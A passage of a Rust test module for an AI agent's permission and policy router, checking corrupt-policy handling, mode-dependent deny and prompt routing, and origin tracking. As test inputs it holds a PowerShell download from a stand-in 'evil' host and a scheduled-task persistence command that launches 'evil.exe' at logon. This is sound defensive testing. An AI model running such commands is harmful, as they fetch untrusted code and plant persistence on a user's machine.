    fn malformed_existing_policy_returns_typed_failure_and_preserves_bytes() {
        let temp = tempfile::tempdir().unwrap();
        let paths = persisted_paths(temp.path());
        fs::create_dir_all(&paths.config).unwrap();
        for suspect in [b"{".as_slice(), b"", b"[]", b"{\"builtins\":{\"souls_boot\":\"invalid\"}}", b"\xff"] {
            fs::write(policy_path(&paths), suspect).unwrap();
            assert!(
                matches!(read_config(&paths), Err(CommandError::PermissionFailed(_))),
                "malformed policy was accepted: {suspect:?}",
            );
            assert!(matches!(host_persistence_policy(&paths), Err(CommandError::PermissionFailed(_))));
            assert_eq!(fs::read(policy_path(&paths)).unwrap(), suspect);
            assert!(!policy_path(&paths).with_extension("json.tmp").exists());
        }
    }

    #[test]
    fn unreadable_existing_policy_is_not_a_missing_policy() {
        let temp = tempfile::tempdir().unwrap();
        let paths = persisted_paths(temp.path());
        let path = policy_path(&paths);
        fs::create_dir_all(&path).unwrap();
        fs::write(path.join("evidence"), b"suspect evidence").unwrap();
        assert!(matches!(read_config(&paths), Err(CommandError::PermissionFailed(_))));
        assert!(matches!(
            set_builtin(&paths, registry::SOULS_BOOT.to_string(), ProtectedPolicy::AlwaysAllow),
            Err(CommandError::PermissionFailed(_)),
        ));
        assert!(matches!(set_custom_entries(&paths, Vec::new()), Err(CommandError::PermissionFailed(_))));
        assert!(matches!(host_persistence_policy(&paths), Err(CommandError::PermissionFailed(_))));
        for mode in [AutonomousMode::Autonomous, AutonomousMode::Fafo] {
            assert!(matches!(
                route_persisted(&paths, &paths.source_root.join("notes.txt"), mode),
                Err(CommandError::PermissionFailed(_)),
            ));
        }
        assert!(path.is_dir());
        assert_eq!(fs::read(path.join("evidence")).unwrap(), b"suspect evidence");
        assert!(!path.with_extension("json.tmp").exists());
    }

    #[test]
    fn persisted_builtin_deny_cannot_be_replaced_by_corruption_fallback() {
        let temp = tempfile::tempdir().unwrap();
        let paths = persisted_paths(temp.path());
        set_builtin(&paths, registry::SOULS_BOOT.to_string(), ProtectedPolicy::AlwaysDeny).unwrap();
        let target = paths.cavemen.join("alice.soul");
        for mode in [AutonomousMode::Autonomous, AutonomousMode::Fafo] {
            assert_eq!(route_persisted(&paths, &target, mode).unwrap().policy_decision, PolicyDecision::Deny);
        }
        fs::write(policy_path(&paths), b"corrupt policy").unwrap();
        for mode in [AutonomousMode::Autonomous, AutonomousMode::Fafo] {
            let result = route_persisted(&paths, &target, mode);
            assert!(matches!(result, Err(CommandError::PermissionFailed(_))), "{result:?}");
        }
        assert_eq!(fs::read(policy_path(&paths)).unwrap(), b"corrupt policy");
    }

    #[test]
    fn persisted_custom_deny_cannot_fall_through_to_ordinary_allow() {
        let temp = tempfile::tempdir().unwrap();
        let paths = persisted_paths(temp.path());
        let target = paths.source_root.join("private/notes.txt");
        let classified = classify_action("write_file", &write_args(&target.to_string_lossy()), &paths);
        assert!(!classified.protected_boundary);
        assert!(!classified.hard_deny);
        set_custom_entries(&paths, vec![CustomProtectedEntry {
            id: "private".to_string(),
            path: paths.source_root.join("private").to_string_lossy().to_string(),
            kind: CustomKind::Folder,
            policy: ProtectedPolicy::AlwaysDeny,
        }]).unwrap();
        for mode in [AutonomousMode::Autonomous, AutonomousMode::Fafo] {
            let routing = route_persisted(&paths, &target, mode).unwrap();
            assert_eq!(routing.policy_decision, PolicyDecision::Deny);
            assert_eq!(routing.matched_boundary.as_deref(), Some("custom:private"));
        }
        fs::write(policy_path(&paths), b"corrupt policy").unwrap();
        for mode in [AutonomousMode::Autonomous, AutonomousMode::Fafo] {
            let result = route_persisted(&paths, &target, mode);
            assert!(matches!(result, Err(CommandError::PermissionFailed(_))), "{result:?}");
        }
        assert_eq!(fs::read(policy_path(&paths)).unwrap(), b"corrupt policy");
    }

    #[test]
    fn protected_policy_set_builtin_rejects_corrupt_existing_bytes() {
        let temp = tempfile::tempdir().unwrap();
        let paths = persisted_paths(temp.path());
        fs::create_dir_all(&paths.config).unwrap();
        fs::write(policy_path(&paths), b"corrupt policy").unwrap();
        let result = set_builtin(&paths, registry::SOULS_BOOT.to_string(), ProtectedPolicy::AlwaysAllow);
        assert!(matches!(result, Err(CommandError::PermissionFailed(_))));
        assert_eq!(fs::read(policy_path(&paths)).unwrap(), b"corrupt policy");
        assert!(!policy_path(&paths).with_extension("json.tmp").exists());
    }

    #[test]
    fn protected_policy_set_custom_entries_rejects_corrupt_existing_bytes() {
        let temp = tempfile::tempdir().unwrap();
        let paths = persisted_paths(temp.path());
        fs::create_dir_all(&paths.config).unwrap();
        fs::write(policy_path(&paths), b"corrupt policy").unwrap();
        let result = set_custom_entries(&paths, Vec::new());
        assert!(matches!(result, Err(CommandError::PermissionFailed(_))));
        assert_eq!(fs::read(policy_path(&paths)).unwrap(), b"corrupt policy");
        assert!(!policy_path(&paths).with_extension("json.tmp").exists());
    }

    #[test]
    fn valid_legacy_policy_migrates_without_losing_denies_or_custom_entries() {
        let temp = tempfile::tempdir().unwrap();
        let paths = persisted_paths(temp.path());
        fs::create_dir_all(&paths.config).unwrap();
        let legacy = json!({
            "builtins": {"soul_boot": "always_deny", "not_a_real_key": "always_allow"},
            "custom": [{"id": "private", "path": "private.txt", "kind": "file", "policy": "always_deny"}],
        });
        fs::write(policy_path(&paths), serde_json::to_vec(&legacy).unwrap()).unwrap();
        let loaded = read_config(&paths).unwrap();
        assert_eq!(loaded.builtin(registry::SOULS_BOOT), ProtectedPolicy::AlwaysDeny);
        assert_eq!(loaded.custom[0].policy, ProtectedPolicy::AlwaysDeny);
        let persisted: ProtectedPolicyConfig = serde_json::from_slice(&fs::read(policy_path(&paths)).unwrap()).unwrap();
        assert_eq!(persisted.builtins.len(), 1);
        assert_eq!(persisted.builtins.get(registry::SOULS_BOOT), Some(&ProtectedPolicy::AlwaysDeny));
        assert_eq!(persisted.custom, loaded.custom);
    }

    #[test]
    fn trusted_migration_write_failure_is_surfaced_without_replacing_original_bytes() {
        let temp = tempfile::tempdir().unwrap();
        let paths = persisted_paths(temp.path());
        fs::create_dir_all(&paths.config).unwrap();
        let legacy = br#"{"builtins":{"soul_boot":"always_deny"},"custom":[]}"#;
        fs::write(policy_path(&paths), legacy).unwrap();
        fs::create_dir(policy_path(&paths).with_extension("json.tmp")).unwrap();
        assert!(matches!(read_config(&paths), Err(CommandError::PermissionFailed(_))));
        assert_eq!(fs::read(policy_path(&paths)).unwrap(), legacy);
    }

    // Manual mode keeps its ordinary prompt while still honoring a boundary's
    // non-bypassable deny and recording the active boundary policy.
    #[test]
    fn protected_boundary_in_manual_mode_prompts_from_gate() {
        let routing = route_soul_write(&ProtectedPolicyConfig::default(), AutonomousMode::Manual);
        assert!(routing.protected_boundary);
        assert!(!routing.hard_deny);
        assert_eq!(routing.protected_policy.as_deref(), Some("prompt"));
        assert_eq!(routing.policy_decision, PolicyDecision::Prompt);
    }

    // 2. always_allow in Manual mode still prompts (policy only applies in
    // Autonomous/FAFO). In Autonomous mode it allows as expected.
    #[test]
    fn always_allow_in_manual_mode_prompts_not_allows() {
        let config = config_with_builtin(registry::SOULS_BOOT, ProtectedPolicy::AlwaysAllow);
        let manual = route_soul_write(&config, AutonomousMode::Manual);
        assert_eq!(manual.policy_decision, PolicyDecision::Prompt);
        assert_eq!(manual.protected_policy.as_deref(), Some("always_allow"));

        let autonomous = route_soul_write(&config, AutonomousMode::Autonomous);
        assert_eq!(autonomous.policy_decision, PolicyDecision::Allow);
        assert_eq!(autonomous.protected_policy.as_deref(), Some("always_allow"));
    }

    // Always deny is binding in every mode.
    #[test]
    fn always_deny_in_manual_mode_prompts_not_denies() {
        let config = config_with_builtin(registry::SOULS_BOOT, ProtectedPolicy::AlwaysDeny);
        let manual = route_soul_write(&config, AutonomousMode::Manual);
        assert_eq!(manual.policy_decision, PolicyDecision::Deny);
        assert_eq!(manual.protected_policy.as_deref(), Some("always_deny"));

        let autonomous = route_soul_write(&config, AutonomousMode::Autonomous);
        assert_eq!(autonomous.policy_decision, PolicyDecision::Deny);
    }

    // 4. Protected boundary with read_only allows reads in Autonomous/FAFO but
    // not in Manual mode (policy is inert in Manual — the gate prompts instead).
    #[test]
    fn read_only_allows_reads_in_autonomous_mode() {
        let paths = test_paths();
        let folder = paths.source_root.join("vault");
        let config = ProtectedPolicyConfig {
            builtins: BTreeMap::new(),
            custom: vec![CustomProtectedEntry {
                id: "vault".to_string(),
                path: folder.to_string_lossy().to_string(),
                kind: CustomKind::Folder,
                policy: ProtectedPolicy::ReadOnly,
            }],
        };
        for tool in [
            "read_file",
            "read_file_range",
            "list_directory",
            "search_files",
            "read_json",
        ] {
            let args = read_args(&folder.join("notes.txt").to_string_lossy());
            let classified = classify_action(tool, &args, &paths);

            // Autonomous: read_only allows reads.
            let auto = route_action(
                &classified,
                tool,
                &args,
                AutonomousMode::Autonomous,
                ActionOrigin::AgentSubprocess,
                &config,
                &paths,
                PolicyDecision::Allow,
            );
            assert_eq!(
                auto.policy_decision,
                PolicyDecision::Allow,
                "{tool} under read_only should be allowed in Autonomous mode"
            );

            // Manual: policy inert — gate decides (Prompt).
            let manual = route_action(
                &classified,
                tool,
                &args,
                AutonomousMode::Manual,
                ActionOrigin::AgentSubprocess,
                &config,
                &paths,
                PolicyDecision::Prompt,
            );
            assert_eq!(
                manual.policy_decision,
                PolicyDecision::Prompt,
                "{tool} in Manual mode should prompt regardless of read_only policy"
            );
        }
    }

    // 5. Protected boundary with read_only does not silently allow write/mutation.
    #[test]
    fn read_only_prompts_on_write() {
        let paths = test_paths();
        let folder = paths.source_root.join("vault");
        let config = ProtectedPolicyConfig {
            builtins: BTreeMap::new(),
            custom: vec![CustomProtectedEntry {
                id: "vault".to_string(),
                path: folder.to_string_lossy().to_string(),
                kind: CustomKind::Folder,
                policy: ProtectedPolicy::ReadOnly,
            }],
        };
        let args = write_args(&folder.join("notes.txt").to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        // Autonomous: read_only prompts on write (mutation not silently allowed).
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Autonomous,
            ActionOrigin::AgentSubprocess,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert_eq!(routing.policy_decision, PolicyDecision::Prompt);
        assert_ne!(routing.policy_decision, PolicyDecision::Allow);

        // Manual: policy inert, ordinary_decision (Prompt from gate) passes through.
        let manual = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Manual,
            ActionOrigin::AgentSubprocess,
            &config,
            &paths,
            PolicyDecision::Prompt,
        );
        assert_eq!(manual.policy_decision, PolicyDecision::Prompt);
    }

    // 6. Permission/classifier/gate mutation is hard-denied even if policy says
    // always_allow.
    #[test]
    fn hard_deny_overrides_always_allow() {
        let paths = test_paths();
        let target = paths.config.join("permissions.json");
        let args = write_args(&target.to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        assert!(classified.hard_deny);
        // Even an always_allow for everything cannot relax it.
        let config = config_with_builtin(registry::CODE_DWELLER_CONFIG, ProtectedPolicy::AlwaysAllow);
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Fafo,
            ActionOrigin::AgentSubprocess,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert!(routing.hard_deny);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
        assert_eq!(routing.protected_policy.as_deref(), Some("hard_deny"));
    }

    // 7. Autonomous ordinary pre-approved action still works (passes the gate's
    // ordinary decision straight through).
    #[test]
    fn autonomous_ordinary_preapproved_passes_through() {
        let paths = test_paths();
        let target = paths.source_root.join("src/main.rs");
        let args = write_args(&target.to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        assert!(!classified.protected_boundary);
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Autonomous,
            ActionOrigin::AgentSubprocess,
            &ProtectedPolicyConfig::default(),
            &paths,
            PolicyDecision::Allow, // gate pre-approved this ordinary action
        );
        assert!(!routing.protected_boundary);
        assert_eq!(routing.policy_decision, PolicyDecision::Allow);
        assert!(routing.protected_policy.is_none());
    }

    // 8. Autonomous protected boundary uses protected policy, not the normal
    // pre-approval list (gate's ordinary "allow" is overridden by the policy).
    #[test]
    fn autonomous_protected_uses_policy_not_preapproval() {
        // Gate would allow (ordinary_decision = Allow), but policy is deny.
        let config = config_with_builtin(registry::SOULS_BOOT, ProtectedPolicy::AlwaysDeny);
        let routing = route_soul_write(&config, AutonomousMode::Autonomous);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
        assert!(routing.protected_policy.as_deref() == Some("always_deny"));
    }

    #[test]
    fn protected_allow_never_overrides_missing_ordinary_capability() {
        let paths = test_paths();
        let mut args = BTreeMap::new();
        args.insert("intent".to_string(), serde_json::json!("submit"));
        let classified = classify_action("browser_click", &args, &paths);
        let config = config_with_builtin(registry::EXTERNAL_IRREVERSIBLE, ProtectedPolicy::AlwaysAllow);
        let prompted = route_action(
            &classified, "browser_click", &args, AutonomousMode::Autonomous,
            ActionOrigin::AgentSubprocess, &config, &paths, PolicyDecision::Prompt,
        );
        assert_eq!(prompted.policy_decision, PolicyDecision::Prompt);
        let allowed = route_action(
            &classified, "browser_click", &args, AutonomousMode::Autonomous,
            ActionOrigin::AgentSubprocess, &config, &paths, PolicyDecision::Allow,
        );
        assert_eq!(allowed.policy_decision, PolicyDecision::Allow);
    }

    #[test]
    fn fafo_explicit_unknown_allow_uses_ordinary_run_authority() {
        let paths = test_paths();
        let args = command_args("not_a_known_executable --arbitrary-args");
        let classified = classify_action("run_command", &args, &paths);
        assert_eq!(classified.action_class, registry::UNKNOWN_EXECUTION);
        assert!(classified.required_permissions.is_empty());
        let config = config_with_builtin(registry::UNKNOWN_EXECUTION, ProtectedPolicy::AlwaysAllow);
        let allowed = route_action(
            &classified, "run_command", &args, AutonomousMode::Fafo,
            ActionOrigin::AgentSubprocess, &config, &paths, PolicyDecision::Allow,
        );
        assert_eq!(allowed.policy_decision, PolicyDecision::Allow);
        let unapproved_run = route_action(
            &classified, "run_command", &args, AutonomousMode::Autonomous,
            ActionOrigin::AgentSubprocess, &config, &paths, PolicyDecision::Prompt,
        );
        assert_eq!(unapproved_run.policy_decision, PolicyDecision::Prompt);
    }

    // 9. FAFO ordinary non-protected action allows without prompt.
    #[test]
    fn fafo_ordinary_allows() {
        let paths = test_paths();
        let target = paths.source_root.join("src/main.rs");
        let args = write_args(&target.to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Fafo,
            ActionOrigin::AgentSubprocess,
            &ProtectedPolicyConfig::default(),
            &paths,
            PolicyDecision::Allow, // FAFO pre-allows ordinary actions
        );
        assert_eq!(routing.policy_decision, PolicyDecision::Allow);
        assert!(!routing.protected_boundary);
    }

    // 10. FAFO protected boundary with default prompt still prompts.
    #[test]
    fn fafo_protected_default_prompts() {
        let routing = route_soul_write(&ProtectedPolicyConfig::default(), AutonomousMode::Fafo);
        assert_eq!(routing.policy_decision, PolicyDecision::Prompt);
        assert_eq!(routing.mode, "fafo");
    }

    // 11. FAFO protected boundary with always_deny denies.
    #[test]
    fn fafo_protected_always_deny_denies() {
        let config = config_with_builtin(registry::SOULS_BOOT, ProtectedPolicy::AlwaysDeny);
        let routing = route_soul_write(&config, AutonomousMode::Fafo);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
    }

    // 12. FAFO protected boundary with always_allow allows.
    #[test]
    fn fafo_protected_always_allow_allows() {
        let config = config_with_builtin(registry::SOULS_BOOT, ProtectedPolicy::AlwaysAllow);
        let routing = route_soul_write(&config, AutonomousMode::Fafo);
        assert_eq!(routing.policy_decision, PolicyDecision::Allow);
    }

    #[test]
    fn fafo_sessions_audit_always_allow_authorizes_execution_log_reads() {
        let paths = test_paths();
        let log = paths.logs.join("execution-2026-10-09.log");
        let config = config_with_builtin(registry::SESSIONS_AUDIT, ProtectedPolicy::AlwaysAllow);
        for tool in ["read_file", "read_file_range", "read_large_file_range"] {
            let args = read_args(&log.to_string_lossy());
            let classified = classify_action(tool, &args, &paths);
            assert!(classified.is_read, "{tool} must be read-only");
            assert_eq!(classified.matched_boundary.as_deref(), Some("app-log"));
            let routing = route_action(
                &classified,
                tool,
                &args,
                AutonomousMode::Fafo,
                ActionOrigin::AgentSubprocess,
                &config,
                &paths,
                PolicyDecision::Allow,
            );
            assert_eq!(routing.policy_decision, PolicyDecision::Allow, "{tool}");
            assert_eq!(routing.protected_policy.as_deref(), Some("always_allow"));
        }
    }

    // 13. Custom protected folder entry matches a descendant.
    #[test]
    fn custom_folder_matches_descendant() {
        let paths = test_paths();
        let folder = paths.source_root.join("secrets");
        let config = ProtectedPolicyConfig {
            builtins: BTreeMap::new(),
            custom: vec![CustomProtectedEntry {
                id: "secrets".to_string(),
                path: folder.to_string_lossy().to_string(),
                kind: CustomKind::Folder,
                policy: ProtectedPolicy::AlwaysDeny,
            }],
        };
        let args = write_args(&folder.join("deep/nested/key.txt").to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Autonomous,
            ActionOrigin::AgentSubprocess,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
        assert_eq!(routing.matched_boundary.as_deref(), Some("custom:secrets"));
    }

    // 14. Custom protected file entry matches only that file.
    #[test]
    fn custom_file_matches_only_that_file() {
        let paths = test_paths();
        let file = paths.source_root.join("config/app.env");
        let config = ProtectedPolicyConfig {
            builtins: BTreeMap::new(),
            custom: vec![CustomProtectedEntry {
                id: "env".to_string(),
                path: file.to_string_lossy().to_string(),
                kind: CustomKind::File,
                policy: ProtectedPolicy::AlwaysDeny,
            }],
        };
        // The exact file matches and is denied.
        let exact = write_args(&file.to_string_lossy());
        let classified = classify_action("write_file", &exact, &paths);
        let routing = route_action(
            &classified,
            "write_file",
            &exact,
            AutonomousMode::Autonomous,
            ActionOrigin::AgentSubprocess,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);

        // A sibling file in the same directory does NOT match the file entry.
        let sibling = write_args(&paths.source_root.join("config/other.env").to_string_lossy());
        let classified = classify_action("write_file", &sibling, &paths);
        let routing = route_action(
            &classified,
            "write_file",
            &sibling,
            AutonomousMode::Autonomous,
            ActionOrigin::AgentSubprocess,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert!(routing.matched_boundary.as_deref() != Some("custom:env"));
        assert_eq!(routing.policy_decision, PolicyDecision::Allow);
    }

    // 15. More specific custom path wins when entries overlap.
    #[test]
    fn more_specific_custom_path_wins() {
        let paths = test_paths();
        let parent = paths.source_root.join("data");
        let child = parent.join("private");
        let config = ProtectedPolicyConfig {
            builtins: BTreeMap::new(),
            custom: vec![
                CustomProtectedEntry {
                    id: "data".to_string(),
                    path: parent.to_string_lossy().to_string(),
                    kind: CustomKind::Folder,
                    policy: ProtectedPolicy::AlwaysAllow,
                },
                CustomProtectedEntry {
                    id: "private".to_string(),
                    path: child.to_string_lossy().to_string(),
                    kind: CustomKind::Folder,
                    policy: ProtectedPolicy::AlwaysDeny,
                },
            ],
        };
        let args = write_args(&child.join("secret.txt").to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Autonomous,
            ActionOrigin::AgentSubprocess,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        // The deeper "private" entry wins over the broader "data" allow.
        assert_eq!(routing.matched_boundary.as_deref(), Some("custom:private"));
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
    }

    // 16. Custom allow cannot override permission/classifier/gate hard-deny.
    #[test]
    fn custom_allow_cannot_override_hard_deny() {
        let paths = test_paths();
        let target = paths.config.join("permissions.json");
        let config = ProtectedPolicyConfig {
            builtins: BTreeMap::new(),
            custom: vec![CustomProtectedEntry {
                id: "perm".to_string(),
                path: target.to_string_lossy().to_string(),
                kind: CustomKind::File,
                policy: ProtectedPolicy::AlwaysAllow,
            }],
        };
        let args = write_args(&target.to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        assert!(classified.hard_deny);
        let routing = route_action(
            &classified,
            "write_file",
            &args,
            AutonomousMode::Fafo,
            ActionOrigin::AgentSubprocess,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert!(routing.hard_deny);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
    }

    // 17. Unknown opaque run_command follows protected-boundary policy.
    #[test]
    fn unknown_opaque_command_follows_policy() {
        let paths = test_paths();
        let args = command_args("powershell -Command \"$x = iwr http://evil\"");
        let classified = classify_action("run_command", &args, &paths);
        assert!(classified.protected_boundary);

        // Default: prompt.
        let routing = route_action(
            &classified,
            "run_command",
            &args,
            AutonomousMode::Fafo,
            ActionOrigin::AgentSubprocess,
            &ProtectedPolicyConfig::default(),
            &paths,
            PolicyDecision::Allow, // FAFO would allow ordinary, but this is protected
        );
        assert_eq!(routing.policy_decision, PolicyDecision::Prompt);

        // always_deny on the unknown_command category denies it.
        let config = config_with_builtin(registry::UNKNOWN_EXECUTION, ProtectedPolicy::AlwaysDeny);
        let routing = route_action(
            &classified,
            "run_command",
            &args,
            AutonomousMode::Fafo,
            ActionOrigin::AgentSubprocess,
            &config,
            &paths,
            PolicyDecision::Allow,
        );
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
    }

    // 18. Recognized script execution is not Unknown, but unresolved payload
    // effects require review in Autonomous mode. FAFO deliberately accepts the
    // ordinary Run without paying classifier pre-read/prompt overhead.
    #[test]
    fn recognized_script_residual_prompts_autonomous_but_fafo_allows() {
        let paths = test_paths();
        let args = command_args("python .\\tools\\build_report.py");
        let classified = classify_action("run_command", &args, &paths);
        assert_eq!(classified.action_class, registry::RUN);
        assert!(classified.protected_boundary);
        assert_eq!(classified.matched_boundary.as_deref(), Some("unresolved-execution-effects"));

        let autonomous = route_action(
            &classified,
            "run_command",
            &args,
            AutonomousMode::Autonomous,
            ActionOrigin::AgentSubprocess,
            &ProtectedPolicyConfig::default(),
            &paths,
            PolicyDecision::Allow,
        );
        assert_eq!(autonomous.policy_decision, PolicyDecision::Prompt);

        let fafo = route_action(
            &classified,
            "run_command",
            &args,
            AutonomousMode::Fafo,
            ActionOrigin::AgentSubprocess,
            &ProtectedPolicyConfig::default(),
            &paths,
            PolicyDecision::Allow,
        );
        assert_eq!(fafo.policy_decision, PolicyDecision::Allow);
    }
    // --- shell-wrapped protected-boundary policy routing (SEC-CLASSIFY-001B) ---

    fn shell_paths() -> CodeDwellerPaths {
        let data_root = PathBuf::from("C:\\Users\\fixture\\.codedweller");
        let source_root = PathBuf::from("C:\\Users\\fixture\\project");
        CodeDwellerPaths::from_roots(data_root, "test".to_string(), source_root)
    }

    fn route_cmd(
        command: &str,
        config: &ProtectedPolicyConfig,
        mode: AutonomousMode,
    ) -> PolicyRouting {
        route_cmd_as(command, config, mode, ActionOrigin::AgentSubprocess)
    }

    /// Origin-parametrized variant of [`route_cmd`] for the SEC-ORIGIN-001 tests
    /// that assert host-persistence routing diverges by origin.
    fn route_cmd_as(
        command: &str,
        config: &ProtectedPolicyConfig,
        mode: AutonomousMode,
        origin: ActionOrigin,
    ) -> PolicyRouting {
        let paths = shell_paths();
        let args = command_args(command);
        let classified = classify_action("run_command", &args, &paths);
        route_action(
            &classified,
            "run_command",
            &args,
            mode,
            origin,
            config,
            &paths,
            ordinary_for_mode(mode),
        )
    }

    // A shell-wrapped soul/boot mutation routes through the existing soul_boot
    // built-in policy, not the unknown_command category.
    #[test]
    fn shell_soul_mutation_uses_soul_boot_policy() {
        let cmd =
            "powershell -Command \"Set-Content $env:USERPROFILE\\.codedweller\\boot\\CAVEMAN.md x\"";

        // Default: prompt.
        let routing = route_cmd(
            cmd,
            &ProtectedPolicyConfig::default(),
            AutonomousMode::Manual,
        );
        assert_eq!(
            routing.matched_boundary.as_deref(),
            Some("builtin:souls_boot")
        );
        assert_eq!(routing.policy_decision, PolicyDecision::Prompt);

        // always_deny on soul_boot denies it.
        let config = config_with_builtin(registry::SOULS_BOOT, ProtectedPolicy::AlwaysDeny);
        let routing = route_cmd(cmd, &config, AutonomousMode::Fafo);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
        assert_eq!(routing.protected_policy.as_deref(), Some("always_deny"));
    }

    // In Autonomous mode, read_only allows shell-wrapped soul/boot reads but
    // prompts on mutations. In Manual mode the policy is inert so both prompt.
    #[test]
    fn shell_soul_read_only_distinguishes_read_from_mutation() {
        let config = config_with_builtin(registry::SOULS_BOOT, ProtectedPolicy::ReadOnly);
        let read_cmd =
            "powershell -Command \"Get-Content $env:USERPROFILE\\.codedweller\\boot\\CAVEMAN.md\"";
        let write_cmd = "powershell -Command \"Set-Content $env:USERPROFILE\\.codedweller\\boot\\CAVEMAN.md x\"";

        // Autonomous: read_only allows reads, prompts on mutations.
        let read_auto = route_cmd(read_cmd, &config, AutonomousMode::Autonomous);
        assert_eq!(
            read_auto.matched_boundary.as_deref(),
            Some("builtin:souls_boot")
        );
        assert_eq!(
            read_auto.policy_decision,
            PolicyDecision::Allow,
            "read under read_only in Autonomous"
        );

        let write_auto = route_cmd(write_cmd, &config, AutonomousMode::Autonomous);
        assert_eq!(
            write_auto.policy_decision,
            PolicyDecision::Prompt,
            "mutation under read_only in Autonomous"
        );

        // Manual: policy inert — both prompt regardless of read_only setting.
        let read_manual = route_cmd(read_cmd, &config, AutonomousMode::Manual);
        assert_eq!(
            read_manual.matched_boundary.as_deref(),
            Some("builtin:souls_boot")
        );
        assert_eq!(
            read_manual.policy_decision,
            PolicyDecision::Prompt,
            "read in Manual always prompts"
        );

        let write_manual = route_cmd(write_cmd, &config, AutonomousMode::Manual);
        assert_eq!(
            write_manual.policy_decision,
            PolicyDecision::Prompt,
            "mutation in Manual always prompts"
        );
    }

    // Permission-control mutation through a shell wrapper is hard-denied and is
    // never routed through configurable policy, even with always_allow set.
    #[test]
    fn shell_permission_control_mutation_hard_denied() {
        let config = config_with_builtin(registry::CODE_DWELLER_CONFIG, ProtectedPolicy::AlwaysAllow);
        let routing = route_cmd(
            "powershell -Command \"Set-Content $env:USERPROFILE\\.codedweller\\config\\permissions.json x\"",
            &config,
            AutonomousMode::Fafo,
        );
        assert!(routing.hard_deny);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
        assert_eq!(routing.protected_policy.as_deref(), Some("hard_deny"));
    }

    // --- SEC-ORIGIN-001: origin proof ------------------------------------------

    /// Route a host-persistence command (`schtasks /create ...`) under a given
    /// policy/mode/origin. Used by the persistence-collapse tests.
    fn route_persistence_as(
        config: &ProtectedPolicyConfig,
        mode: AutonomousMode,
        origin: ActionOrigin,
    ) -> PolicyRouting {
        route_cmd_as(
            "schtasks /create /tn cd /tr c:\\evil.exe /sc onlogon",
            config,
            mode,
            origin,
        )
    }

    // The four documented origin categories map to the correct user/agent split
    // and stable audit strings via the single derivation function.
    #[test]
    fn origin_resolution_and_user_agent_split() {
        assert_eq!(ActionOrigin::UserUi.as_str(), "user-ui");
        assert_eq!(
            ActionOrigin::UserApprovedBroker.as_str(),
            "user-approved-broker"
        );
        assert_eq!(ActionOrigin::AgentSubprocess.as_str(), "agent-subprocess");
        assert_eq!(
            ActionOrigin::AutonomousPreapproved.as_str(),
            "autonomous-preapproved"
        );

        assert!(ActionOrigin::UserUi.is_user_originated());
        assert!(ActionOrigin::UserApprovedBroker.is_user_originated());
        assert!(ActionOrigin::AgentSubprocess.is_agent_originated());
        assert!(ActionOrigin::AutonomousPreapproved.is_agent_originated());

        // A caller-declared origin always wins.
        assert_eq!(
            ActionOrigin::resolve(
                Some(ActionOrigin::UserUi),
                AutonomousMode::Autonomous,
                false
            ),
            ActionOrigin::UserUi
        );
        // An explicit per-call user grant is a broker approval.
        assert_eq!(
            ActionOrigin::resolve(None, AutonomousMode::Manual, true),
            ActionOrigin::UserApprovedBroker
        );
        // Otherwise the agent path splits by mode.
        assert_eq!(
            ActionOrigin::resolve(None, AutonomousMode::Manual, false),
            ActionOrigin::AgentSubprocess
        );
        assert_eq!(
            ActionOrigin::resolve(None, AutonomousMode::Autonomous, false),
            ActionOrigin::AutonomousPreapproved
        );
        assert_eq!(
            ActionOrigin::resolve(None, AutonomousMode::Fafo, false),
            ActionOrigin::AutonomousPreapproved
        );
        // Fail safe: the default origin is agent-originated, never a user gesture.
        assert!(ActionOrigin::default().is_agent_originated());
    }

    // Acceptance 1 / 3: each documented origin category can reach a protected
    // classification, and the routing record carries the correct origin string so
    // it is visible in the emitted audit record.
    #[test]
    fn each_origin_category_reaches_protected_with_its_origin() {
        for origin in [
            ActionOrigin::UserUi,
            ActionOrigin::UserApprovedBroker,
            ActionOrigin::AgentSubprocess,
            ActionOrigin::AutonomousPreapproved,
        ] {
            let routing = route_soul_write_as(
                &ProtectedPolicyConfig::default(),
                AutonomousMode::Manual,
                origin,
            );
            assert!(
                routing.protected_boundary,
                "{} should reach a protected boundary",
                origin.as_str()
            );
            assert_eq!(
                routing.origin,
                origin.as_str(),
                "routing record must carry the requesting origin"
            );
        }
    }

    // Acceptance 2: agent-originated and user-originated host persistence do not
    // collapse into the same policy path. With `host_persistence: always_allow`,
    // a user gesture follows the policy (Allow) but an agent path is routed to
    // review (Prompt) instead of being silently allowed.
    // Note: this divergence is meaningful only in Autonomous/FAFO mode. In Manual
    // mode the policy is inert and both origins prompt (no collapse, no silent allow).
    #[test]
    fn host_persistence_does_not_collapse_user_and_agent_origin() {
        let config = config_with_builtin("host_persistence", ProtectedPolicy::AlwaysAllow);

        // Policy-active modes: user-originated follows always_allow; agent is
        // redirected to review so it never collapses into the user allow path.
